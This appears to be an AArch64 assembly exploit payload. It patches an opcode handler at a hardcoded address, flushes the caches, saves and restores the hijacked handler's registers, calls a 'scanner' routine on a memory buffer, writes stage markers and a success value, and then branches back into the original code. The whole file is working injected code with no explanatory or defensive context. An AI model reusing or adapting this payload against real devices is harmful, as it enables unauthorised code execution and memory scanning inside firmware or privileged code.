.section .text
.global payload
payload:
    /* restore the op 0x66 handler */
    movz x11, #0x02D0
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x4, lsl #32
    movz w12, #0x03E4
    movk w12, #0xAA00, lsl #16
    str  w12, [x11]
    dsb  sy
    ic   iallu
    dsb  sy
    isb

    /* stage 1 */
    movz x9, #0x02C0
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x1111
    movk w10, #0x1111, lsl #16
    str  w10, [x9]

    /* save handler x0/x30 */
    movz x9, #0x0220
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  x0, [x9]
    str  x30, [x9, #8]

    /* scanner(buffer=0x4_1464_0000) */
    movz x1, #0x0000
    movk x1, #0x1464, lsl #16
    movk x1, #0x4, lsl #32
    movz x11, #0x75D0
    movk x11, #0x1D3C, lsl #16
    movk x11, #0x1, lsl #32
    blr  x11

    /* stage 2 and success */
    movz x9, #0x02C4
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x2222
    movk w10, #0x2222, lsl #16
    str  w10, [x9]
    movz x9, #0x02C8
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x5A5A
    movk w10, #0xC0DE, lsl #16
    str  w10, [x9]

    /* restore handler x0/x30 */
    movz x9, #0x0220
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    ldr  x0, [x9]
    ldr  x30, [x9, #8]

    /* stage 3 */
    movz x9, #0x02CC
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x3333
    movk w10, #0x3333, lsl #16
    str  w10, [x9]
    dsb  sy

    mov  x4, x0
    movz x11, #0x02D4
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x1, lsl #32
    br   x11
